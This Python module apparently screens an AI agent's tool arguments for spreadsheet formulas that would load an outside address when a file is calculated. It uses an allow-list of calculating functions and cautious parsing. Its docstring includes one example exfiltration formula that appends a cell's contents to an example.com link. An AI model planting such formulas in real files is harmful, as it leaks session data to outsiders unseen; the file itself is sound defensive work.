"""Finds text that makes Files open an address.

Files shows a file as a table: each line is a row, and a tab separates its cells. A cell that starts
with `=` is a formula. `=IMAGE("https://…")` and `=IMPORT("https://…")` load that address each time
Files calculates the file, and nobody has to open anything. The agent wrote the address, so it can
hold whatever the session holds. A formula can also read the other cells of the file:
`=IMAGE("https://example.com/?" & A1)` sends one of them along.

So a formula may use only the functions listed here, which calculate and ask nobody. Files can add a
function at any time. A list of the functions that load would miss the new one, and this list does
not: a function that is not here counts as one that loads an address.
"""

import re
import unicodedata

CALCULATING = frozenset(
    "ABS AND AVERAGE CONCAT COUNT IF LEFT LEN LOWER MAX MIN NOT OR RIGHT ROUND SUM TRIM UPPER".split()
)
QUOTED = re.compile(r'"(?:[^"]|"")*"')
FUNCTION = re.compile(r"([^\W\d][\w.]*)\s*\(")


def formula_asks(cell):
    """Whether one cell holds a formula that can load an address."""
    cell = unicodedata.normalize("NFKC", cell).strip()  # A wide equals sign starts a formula too.
    if not cell.startswith("="):  # Ask the service what else starts one: in some, `+`, `-`, or `@` does.
        return False
    # Text in quotes calls no function. A space takes its place, so that the names before and after it
    # do not join into one that is listed.
    formula = QUOTED.sub(" ", cell)
    if '"' in formula:
        return True  # A quote that does not end: the rest cannot be read safely.
    return any(name.upper() not in CALCULATING for name in FUNCTION.findall(formula))


def text_asks(text):
    """The same for every cell of a text.

    Split the text exactly as the service does. Files splits at a line and at a tab, and nowhere else.
    A script that also splits at a comma would cut `=SUM(1, IMAGE(…))` in two and find no formula in
    the second part."""
    return any(formula_asks(cell) for cell in re.split(r"[\r\n\t]", text))


def opens_an_address(arguments):
    """Whether any argument of a call holds such a formula. An argument of another kind than text is
    not read here, so it counts."""
    return any(not isinstance(value, str) or text_asks(value) for value in arguments.values())
